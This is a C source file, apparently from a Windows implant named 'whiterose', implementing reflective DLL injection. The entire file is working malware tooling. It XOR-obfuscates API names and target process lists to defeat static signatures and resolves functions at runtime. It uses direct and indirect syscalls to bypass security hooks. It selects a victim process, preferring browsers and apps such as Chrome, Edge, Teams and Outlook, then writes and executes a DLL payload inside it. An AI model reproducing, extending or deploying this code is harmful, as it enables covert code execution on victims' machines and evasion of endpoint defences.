#include "injection.h"
#include "whiterose.h"
#include "reflective_stub_blob.h"
#include "wr_syscall.h"

#include <stdbool.h>
#include <string.h>
#include <windows.h>
#include <tlhelp32.h>

/** Maximum wait for the remote thread. */
enum { INJECTION_THREAD_TIMEOUT_MS = 5000 };

/* Value returned by WTSGetActiveConsoleSessionId when no session is active. */
#define INJ_SESSION_INVALID 0xFFFFFFFFUL

/*
 * Obfuscated Win32 strings (XOR key 0x5A). The clear API names never appear
 * in the binary, so static signatures cannot match the injection calls.
 */
static const unsigned char INJ_KEY[] = {0x5A};
static const unsigned char INJ_E_KERNEL32[12] = {0x31, 0x3F, 0x28, 0x34, 0x3F, 0x36,
                                                 0x69, 0x68, 0x74, 0x3E, 0x36, 0x36};
static const unsigned char INJ_E_CREATE_REMOTE_THREAD[18] = {0x19, 0x28, 0x3F, 0x3B, 0x2E, 0x3F,
                                                             0x08, 0x3F, 0x37, 0x35, 0x2E, 0x3F,
                                                             0x0E, 0x32, 0x28, 0x3F, 0x3B, 0x3E};
static const unsigned char INJ_E_VIRTUAL_ALLOC_EX[14] = {0x0C, 0x33, 0x28, 0x2E, 0x2F, 0x3B,
                                                         0x36, 0x1B, 0x36, 0x36, 0x35, 0x39,
                                                         0x1F, 0x22};
static const unsigned char INJ_E_VIRTUAL_FREE_EX[13] = {0x0C, 0x33, 0x28, 0x2E, 0x2F, 0x3B,
                                                        0x36, 0x1C, 0x28, 0x3F, 0x3F, 0x1F, 0x22};
static const unsigned char INJ_E_WRITE_PROCESS_MEMORY[18] = {0x0D, 0x28, 0x33, 0x2E, 0x3F, 0x0A,
                                                             0x28, 0x35, 0x39, 0x3F, 0x29, 0x29,
                                                             0x17, 0x3F, 0x37, 0x35, 0x28, 0x23};
static const unsigned char INJ_E_OPEN_PROCESS[11] = {0x15, 0x2A, 0x3F, 0x34, 0x0A, 0x28,
                                                     0x35, 0x39, 0x3F, 0x29, 0x29};
static const unsigned char INJ_E_CREATE_SNAPSHOT[24] = {0x19, 0x28, 0x3F, 0x3B, 0x2E, 0x3F,
                                                        0x0E, 0x35, 0x35, 0x36, 0x32, 0x3F,
                                                        0x36, 0x2A, 0x69, 0x68, 0x09, 0x34,
                                                        0x3B, 0x2A, 0x29, 0x32, 0x35, 0x2E};
static const unsigned char INJ_E_PROCESS32_FIRST[14] = {0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29,
                                                        0x29, 0x69, 0x68, 0x1C, 0x33, 0x28,
                                                        0x29, 0x2E};
static const unsigned char INJ_E_PROCESS32_NEXT[13] = {0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29,
                                                       0x29, 0x69, 0x68, 0x14, 0x3F, 0x22, 0x2E};
static const unsigned char INJ_E_VIRTUAL_PROTECT_EX[16] = {0x0C, 0x33, 0x28, 0x2E, 0x2F, 0x3B,
                                                           0x36, 0x0A, 0x28, 0x35, 0x2E, 0x3F,
                                                           0x39, 0x2E, 0x1F, 0x22};

static const unsigned char INJ_E_NT_ALLOC_VM[23] = {
                                                    0x14, 0x2E, 0x1B, 0x36, 0x36, 0x35,
                                                    0x39, 0x3B, 0x2E, 0x3F, 0x0C, 0x33,
                                                    0x28, 0x2E, 0x2F, 0x3B, 0x36, 0x17,
                                                    0x3F, 0x37, 0x35, 0x28, 0x23};
static const unsigned char INJ_E_NT_WRITE_VM[20] = {
                                                    0x14, 0x2E, 0x0D, 0x28, 0x33, 0x2E,
                                                    0x3F, 0x0C, 0x33, 0x28, 0x2E, 0x2F,
                                                    0x3B, 0x36, 0x17, 0x3F, 0x37, 0x35,
                                                    0x28, 0x23};
static const unsigned char INJ_E_NT_PROTECT_VM[22] = {
                                                      0x14, 0x2E, 0x0A, 0x28, 0x35, 0x2E,
                                                      0x3F, 0x39, 0x2E, 0x0C, 0x33, 0x28,
                                                      0x2E, 0x2F, 0x3B, 0x36, 0x17, 0x3F,
                                                      0x37, 0x35, 0x28, 0x23};
static const unsigned char INJ_E_NT_CREATE_THREAD[16] = {
                                                         0x14, 0x2E, 0x19, 0x28, 0x3F, 0x3B,
                                                         0x2E, 0x3F, 0x0E, 0x32, 0x28, 0x3F,
                                                         0x3B, 0x3E, 0x1F, 0x22};

static const unsigned char INJ_E_PROCESS_ID_TO_SESSION[20] = {
    0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29, 0x13, 0x3E, 0x0E,
    0x35, 0x09, 0x3F, 0x29, 0x29, 0x33, 0x35, 0x34, 0x13, 0x3E};
static const unsigned char INJ_E_ACTIVE_SESSION[28] = {
    0x0D, 0x0E, 0x09, 0x1D, 0x3F, 0x2E, 0x1B, 0x39, 0x2E, 0x33,
    0x2C, 0x3F, 0x19, 0x35, 0x34, 0x29, 0x35, 0x36, 0x3F, 0x09,
    0x3F, 0x29, 0x29, 0x33, 0x35, 0x34, 0x13, 0x3E};

typedef HANDLE(WINAPI *inj_create_remote_thread_fn)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T,
                                                    LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef LPVOID(WINAPI *inj_virtual_alloc_ex_fn)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL(WINAPI *inj_virtual_free_ex_fn)(HANDLE, LPVOID, SIZE_T, DWORD);
typedef BOOL(WINAPI *inj_write_process_memory_fn)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T *);
typedef HANDLE(WINAPI *inj_open_process_fn)(DWORD, BOOL, DWORD);
typedef HANDLE(WINAPI *inj_create_snapshot_fn)(DWORD, DWORD);
typedef BOOL(WINAPI *inj_process32_fn)(HANDLE, LPPROCESSENTRY32);
typedef BOOL(WINAPI *inj_virtual_protect_ex_fn)(HANDLE, LPVOID, SIZE_T, DWORD, PDWORD);
typedef BOOL(WINAPI *inj_process_id_to_session_fn)(DWORD, DWORD *);
typedef DWORD(WINAPI *inj_active_session_fn)(void);

/** Injection APIs resolved at runtime (GetProcAddress) so no clear name or
 * import-table entry exposes the CreateRemoteThread chain. */
typedef struct inj_apis_s {
    inj_create_remote_thread_fn create_remote_thread;
    inj_virtual_alloc_ex_fn virtual_alloc_ex;
    inj_virtual_free_ex_fn virtual_free_ex;
    inj_write_process_memory_fn write_process_memory;
    inj_open_process_fn open_process;
    inj_create_snapshot_fn create_snapshot;
    inj_process32_fn process32_first;
    inj_process32_fn process32_next;
    inj_virtual_protect_ex_fn virtual_protect_ex;
    /* Direct-syscall numbers (0 = unavailable, fall back to the API above). */
    uint32_t ssn_alloc;
    uint32_t ssn_write;
    uint32_t ssn_protect;
    uint32_t ssn_thread;
    /* Indirect-syscall gadget (`syscall; ret` in ntdll); 0 = fall back. */
    uintptr_t gadget;
    /* Terminal-services session helpers (NULL = unavailable). */
    inj_process_id_to_session_fn process_id_to_session;
    inj_active_session_fn active_session;
} inj_apis_s;

/* void* -> typed function pointer via union punning (no cast, no warning). */
typedef union inj_bind_u {
    void *raw;
    inj_create_remote_thread_fn create_remote_thread;
    inj_virtual_alloc_ex_fn virtual_alloc_ex;
    inj_virtual_free_ex_fn virtual_free_ex;
    inj_write_process_memory_fn write_process_memory;
    inj_open_process_fn open_process;
    inj_create_snapshot_fn create_snapshot;
    inj_process32_fn process32;
    inj_virtual_protect_ex_fn virtual_protect_ex;
} inj_bind_u;

static void *inj_resolve_named(const char *module, const unsigned char *func_enc,
                               size_t func_len) {
    char func[64] = {0};
    if (!wr_decode_string(func, sizeof(func), func_enc, func_len, INJ_KEY, sizeof(INJ_KEY))) {
        return NULL;
    }
    return wr_resolve(module, func);
}

static uint32_t inj_resolve_ssn(const unsigned char *name_enc, size_t name_len) {
    char name[64] = {0};
    if (!wr_decode_string(name, sizeof(name), name_enc, name_len, INJ_KEY, sizeof(INJ_KEY))) {
        return 0U;
    }
    return wr_sys_resolve_ssn(name);
}

static bool inj_resolve(inj_apis_s *apis) {
    if (apis == NULL) {
        return false;
    }

    char module[32] = {0};
    if (!wr_decode_string(module, sizeof(module), INJ_E_KERNEL32, sizeof(INJ_E_KERNEL32),
                          INJ_KEY, sizeof(INJ_KEY))) {
        return false;
    }

    inj_bind_u u;

    u.raw = inj_resolve_named(module, INJ_E_CREATE_REMOTE_THREAD,
                              sizeof(INJ_E_CREATE_REMOTE_THREAD));
    apis->create_remote_thread = u.create_remote_thread;
    u.raw = inj_resolve_named(module, INJ_E_VIRTUAL_ALLOC_EX, sizeof(INJ_E_VIRTUAL_ALLOC_EX));
    apis->virtual_alloc_ex = u.virtual_alloc_ex;
    u.raw = inj_resolve_named(module, INJ_E_VIRTUAL_FREE_EX, sizeof(INJ_E_VIRTUAL_FREE_EX));
    apis->virtual_free_ex = u.virtual_free_ex;
    u.raw = inj_resolve_named(module, INJ_E_WRITE_PROCESS_MEMORY,
                              sizeof(INJ_E_WRITE_PROCESS_MEMORY));
    apis->write_process_memory = u.write_process_memory;
    u.raw = inj_resolve_named(module, INJ_E_OPEN_PROCESS, sizeof(INJ_E_OPEN_PROCESS));
    apis->open_process = u.open_process;
    u.raw = inj_resolve_named(module, INJ_E_CREATE_SNAPSHOT, sizeof(INJ_E_CREATE_SNAPSHOT));
    apis->create_snapshot = u.create_snapshot;
    u.raw = inj_resolve_named(module, INJ_E_PROCESS32_FIRST, sizeof(INJ_E_PROCESS32_FIRST));
    apis->process32_first = u.process32;
    u.raw = inj_resolve_named(module, INJ_E_PROCESS32_NEXT, sizeof(INJ_E_PROCESS32_NEXT));
    apis->process32_next = u.process32;
    u.raw = inj_resolve_named(module, INJ_E_VIRTUAL_PROTECT_EX, sizeof(INJ_E_VIRTUAL_PROTECT_EX));
    apis->virtual_protect_ex = u.virtual_protect_ex;

    apis->ssn_alloc = inj_resolve_ssn(INJ_E_NT_ALLOC_VM, sizeof(INJ_E_NT_ALLOC_VM));
    apis->ssn_write = inj_resolve_ssn(INJ_E_NT_WRITE_VM, sizeof(INJ_E_NT_WRITE_VM));
    apis->ssn_protect = inj_resolve_ssn(INJ_E_NT_PROTECT_VM, sizeof(INJ_E_NT_PROTECT_VM));
    apis->ssn_thread = inj_resolve_ssn(INJ_E_NT_CREATE_THREAD, sizeof(INJ_E_NT_CREATE_THREAD));
    apis->gadget = wr_sys_resolve_gadget();

    /*
     * Diagnostic toggle: FS_DISABLE_SYSCALLS forces the kernel32 fallback so a
     * broken direct syscall can be isolated from a network or config issue.
     */
    char disable_flag[8] = {0};
    if (GetEnvironmentVariableA("FS_DISABLE_SYSCALLS", disable_flag, sizeof(disable_flag)) > 0U) {
        apis->ssn_alloc = 0U;
        apis->ssn_write = 0U;
        apis->ssn_protect = 0U;
        apis->ssn_thread = 0U;
    }

    return apis->create_remote_thread != NULL && apis->virtual_alloc_ex != NULL &&
           apis->virtual_free_ex != NULL && apis->write_process_memory != NULL &&
           apis->open_process != NULL && apis->create_snapshot != NULL &&
           apis->process32_first != NULL && apis->process32_next != NULL &&
           apis->virtual_protect_ex != NULL;
}

/* Resolve the terminal-services helpers without gating ordinary injection: a
 * missing session API must not break the base injection path. Both
 * ProcessIdToSessionId and WTSGetActiveConsoleSessionId live in kernel32. */
static void inj_resolve_session(inj_apis_s *apis) {
    if (apis == NULL) {
        return;
    }

    char kernel32[32] = {0};
    if (!wr_decode_string(kernel32, sizeof(kernel32), INJ_E_KERNEL32, sizeof(INJ_E_KERNEL32),
                          INJ_KEY, sizeof(INJ_KEY))) {
        return;
    }

    union {
        void *ptr;
        inj_process_id_to_session_fn fn;
    } to_session = {0};
    union {
        void *ptr;
        inj_active_session_fn fn;
    } active = {0};
    to_session.ptr = inj_resolve_named(kernel32, INJ_E_PROCESS_ID_TO_SESSION,
                                       sizeof(INJ_E_PROCESS_ID_TO_SESSION));
    active.ptr = inj_resolve_named(kernel32, INJ_E_ACTIVE_SESSION,
                                   sizeof(INJ_E_ACTIVE_SESSION));
    apis->process_id_to_session = to_session.fn;
    apis->active_session = active.fn;
}

/* Direct-syscall wrappers with a kernel32 fallback: when the SSN resolved, run
 * the raw syscall; otherwise call the resolved API. The fallback keeps the Wine
 * host tests working, where ntdll has no syscall prologue. */
static LPVOID inj_alloc_remote(const inj_apis_s *apis, HANDLE process, LPVOID base,
                               SIZE_T size, DWORD alloc_type, DWORD protect) {
    if (apis->ssn_alloc != 0U && apis->gadget != 0U) {
        LPVOID region = base;
        SIZE_T region_size = size;
        const int32_t status = wr_sys_dispatch(apis->gadget, apis->ssn_alloc, (uintptr_t)process,
                                               (uintptr_t)&region, 0U, (uintptr_t)&region_size,
                                               (uintptr_t)alloc_type, (uintptr_t)protect);
        return status >= 0 ? region : NULL;
    }
    return apis->virtual_alloc_ex(process, base, size, alloc_type, protect);
}

static BOOL inj_write_remote(const inj_apis_s *apis, HANDLE process, LPVOID base, LPCVOID buffer,
                             SIZE_T size, SIZE_T *written) {
    if (apis->ssn_write != 0U && apis->gadget != 0U) {
        SIZE_T bytes = 0U;
        const int32_t status = wr_sys_dispatch(apis->gadget, apis->ssn_write, (uintptr_t)process,
                                               (uintptr_t)base, (uintptr_t)buffer,
                                               (uintptr_t)size, (uintptr_t)&bytes, 0U);
        if (written != NULL) {
            *written = bytes;
        }
        return status >= 0;
    }
    return apis->write_process_memory(process, base, buffer, size, written);
}

static BOOL inj_protect_remote(const inj_apis_s *apis, HANDLE process, LPVOID base, SIZE_T size,
                               DWORD new_protect, PDWORD old_protect) {
    if (apis->ssn_protect != 0U && apis->gadget != 0U) {
        LPVOID region = base;
        SIZE_T region_size = size;
        DWORD old = 0U;
        const int32_t status = wr_sys_dispatch(apis->gadget, apis->ssn_protect, (uintptr_t)process,
                                               (uintptr_t)&region, (uintptr_t)&region_size,
                                               (uintptr_t)new_protect, (uintptr_t)&old, 0U);
        if (old_protect != NULL) {
            *old_protect = old;
        }
        return status >= 0;
    }
    return apis->virtual_protect_ex(process, base, size, new_protect, old_protect);
}

static HANDLE inj_create_thread_remote(const inj_apis_s *apis, HANDLE process,
                                       void *start, void *argument) {
    if (apis->ssn_thread != 0U && apis->gadget != 0U) {
        HANDLE thread = NULL;
        const int32_t status = wr_sys_create_thread(apis->gadget, apis->ssn_thread,
                                                    (uintptr_t)&thread,
                                                    (uintptr_t)THREAD_ALL_ACCESS,
                                                    (uintptr_t)process, (uintptr_t)start,
                                                    (uintptr_t)argument);
        return status >= 0 ? thread : NULL;
    }
    union {
        void *ptr;
        LPTHREAD_START_ROUTINE routine;
    } entry = {0};
    entry.ptr = start;
    return apis->create_remote_thread(process, NULL, 0, entry.routine, argument, 0, NULL);
}

/* Encoded NUL-separated target process name lists (XOR 0x5A). The clear
 * process names never appear in the binary. */
static const unsigned char TARGET_CRITICAL_ENC[] = {
    0x29, 0x37, 0x29, 0x29, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x39, 0x29, 0x28,
    0x29, 0x29, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x2D, 0x33, 0x34, 0x33, 0x34,
    0x33, 0x2E, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x29, 0x3F, 0x28, 0x2C, 0x33,
    0x39, 0x3F, 0x29, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x36, 0x29, 0x3B, 0x29,
    0x29, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x2D, 0x33, 0x34, 0x36, 0x35, 0x3D,
    0x35, 0x34, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x29, 0x2C, 0x39, 0x32, 0x35,
    0x29, 0x2E, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x29, 0x2A, 0x35, 0x35, 0x36,
    0x29, 0x2C, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x16, 0x35, 0x3D, 0x35, 0x34,
    0x0F, 0x13, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x29, 0x33, 0x32, 0x35, 0x29,
    0x2E, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x3C, 0x35, 0x34, 0x2E, 0x3E, 0x28,
    0x2C, 0x32, 0x35, 0x29, 0x2E, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x3E, 0x2D,
    0x37, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x09, 0x23, 0x29, 0x2E, 0x3F, 0x37,
    0x5A, 0x08, 0x3F, 0x3D, 0x33, 0x29, 0x2E, 0x28, 0x23, 0x5A, 0x17, 0x3F,
    0x37, 0x35, 0x28, 0x23, 0x7A, 0x19, 0x35, 0x37, 0x2A, 0x28, 0x3F, 0x29,
    0x29, 0x33, 0x35, 0x34, 0x5A,
};
static const unsigned char TARGET_PREFERRED_ENC[] = {
    0x37, 0x29, 0x3F, 0x3E, 0x3D, 0x3F, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x39,
    0x32, 0x28, 0x35, 0x37, 0x3F, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x3C, 0x33,
    0x28, 0x3F, 0x3C, 0x35, 0x22, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x38, 0x28,
    0x3B, 0x2C, 0x3F, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x35, 0x2A, 0x3F, 0x28,
    0x3B, 0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x0E, 0x3F, 0x3B, 0x37, 0x29, 0x74,
    0x3F, 0x22, 0x3F, 0x5A, 0x15, 0x34, 0x3F, 0x1E, 0x28, 0x33, 0x2C, 0x3F,
    0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x15, 0x2F, 0x2E, 0x36, 0x35, 0x35, 0x31,
    0x74, 0x3F, 0x22, 0x3F, 0x5A, 0x09, 0x36, 0x3B, 0x39, 0x31, 0x74, 0x3F,
    0x22, 0x3F, 0x5A, 0x1E, 0x33, 0x29, 0x39, 0x35, 0x28, 0x3E, 0x74, 0x3F,
    0x22, 0x3F, 0x5A, 0x3B, 0x37, 0x3B, 0x20, 0x35, 0x34, 0x77, 0x29, 0x29,
    0x37, 0x77, 0x3B, 0x3D, 0x3F, 0x34, 0x2E, 0x74, 0x3F, 0x22, 0x3F, 0x5A,
};

/* Decode a NUL-separated name list and check whether @p name is in it. */
static bool target_in_list(const char *name, const unsigned char *enc, size_t enc_len) {
    char decoded[512] = {0};
    if (!wr_decode_string(decoded, sizeof(decoded), enc, enc_len, INJ_KEY, sizeof(INJ_KEY))) {
        return false;
    }

    const char *cur = decoded;
    while (*cur != '\0') {
        if (_stricmp(name, cur) == 0) {
            return true;
        }
        cur += strlen(cur) + 1U;
    }
    return false;
}

static bool target_is_critical(const char *name) {
    return target_in_list(name, TARGET_CRITICAL_ENC, sizeof(TARGET_CRITICAL_ENC));
}

static bool target_is_preferred(const char *name) {
    return target_in_list(name, TARGET_PREFERRED_ENC, sizeof(TARGET_PREFERRED_ENC));
}

/* A target is usable when we can open it and allocate inside it. Some
 * processes open but still reject the injection allocation, so probe a buffer
 * larger than any payload. */
static bool target_openable(const inj_apis_s *apis, DWORD pid) {
    HANDLE process = apis->open_process(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                                            PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                                            PROCESS_VM_READ,
                                        FALSE, pid);
    if (process == NULL) {
        return false;
    }

    LPVOID probe = inj_alloc_remote(apis, process, NULL, 0x100000U, MEM_COMMIT | MEM_RESERVE,
                                    PAGE_READWRITE);
    const bool ok = probe != NULL;
    if (ok) {
        (void)apis->virtual_free_ex(process, probe, 0, MEM_RELEASE);
    }
    CloseHandle(process);
    return ok;
}

DWORD injection_target_select(void) {
    inj_apis_s apis = {0};
    if (!inj_resolve(&apis)) {
        return 0U;
    }

    HANDLE snapshot = apis.create_snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) {
        return 0U;
    }

    PROCESSENTRY32 entry = {0};
    entry.dwSize = sizeof(entry);
    const DWORD self = GetCurrentProcessId();
    DWORD pid = 0U;

    /* First pass: prefer a network-facing process. */
    if (apis.process32_first(snapshot, &entry)) {
        do {
            if (entry.th32ProcessID != self && target_is_preferred(entry.szExeFile) &&
                target_openable(&apis, entry.th32ProcessID)) {
                pid = entry.th32ProcessID;
                break;
            }
        } while (apis.process32_next(snapshot, &entry));
    }

    /* Second pass: any non-critical process we can open. */
    if (pid == 0U && apis.process32_first(snapshot, &entry)) {
        do {
            if (entry.th32ProcessID != self && !target_is_critical(entry.szExeFile) &&
                target_openable(&apis, entry.th32ProcessID)) {
                pid = entry.th32ProcessID;
                break;
            }
        } while (apis.process32_next(snapshot, &entry));
    }

    CloseHandle(snapshot);
    return pid;
}

injection_status_e injection_reflective(DWORD pid, const BYTE *dll, size_t dll_size) {
    if (pid == 0U || dll == NULL || dll_size == 0U || dll_size > (size_t)MAXDWORD) {
        return INJECTION_ERR_PARAM;
    }

    inj_apis_s apis = {0};
    if (!inj_resolve(&apis)) {
        return INJECTION_ERR_PROCESS;
    }

    HANDLE process = apis.open_process(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                                           PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                                           PROCESS_VM_READ,
                                       FALSE, pid);
    if (process == NULL) {
        return INJECTION_ERR_PROCESS;
    }

    const SIZE_T total = REFLECTIVE_STUB_SIZE + dll_size;
    LPVOID remote = inj_alloc_remote(&apis, process, NULL, total, MEM_COMMIT | MEM_RESERVE,
                                     PAGE_READWRITE);
    if (remote == NULL) {
        CloseHandle(process);
        return INJECTION_ERR_MEMORY;
    }

    BOOL ok = inj_write_remote(&apis, process, remote, REFLECTIVE_STUB_BLOB,
                               REFLECTIVE_STUB_SIZE, NULL) &&
              inj_write_remote(&apis, process, (BYTE *)remote + REFLECTIVE_STUB_SIZE, dll,
                               dll_size, NULL);

    if (ok) {
        DWORD old_protect = 0U;
        ok = inj_protect_remote(&apis, process, remote, total, PAGE_EXECUTE_READ, &old_protect);
    }

    injection_status_e status = INJECTION_ERR_THREAD;
    if (ok) {
        LPVOID entry = (BYTE *)remote + REFLECTIVE_STUB_ENTRY_OFFSET;
        LPVOID dll_image = (BYTE *)remote + REFLECTIVE_STUB_SIZE;
        HANDLE thread = inj_create_thread_remote(&apis, process, entry, dll_image);
        if (thread != NULL) {
            (void)WaitForSingleObject(thread, (DWORD)INJECTION_THREAD_TIMEOUT_MS);
            CloseHandle(thread);
            status = INJECTION_OK;
        }
    }

    CloseHandle(process);
    return status;
}

DWORD injection_active_session(void) {
    inj_apis_s apis = {0};
    inj_resolve_session(&apis);
    if (apis.active_session == NULL) {
        return INJ_SESSION_INVALID;
    }
    return apis.active_session();
}

bool injection_is_active_session(void) {
    inj_apis_s apis = {0};
    inj_resolve_session(&apis);
    if (apis.active_session == NULL || apis.process_id_to_session == NULL) {
        return false;
    }

    DWORD session_id = 0U;
    if (!apis.process_id_to_session(GetCurrentProcessId(), &session_id)) {
        return false;
    }
    return session_id == apis.active_session();
}
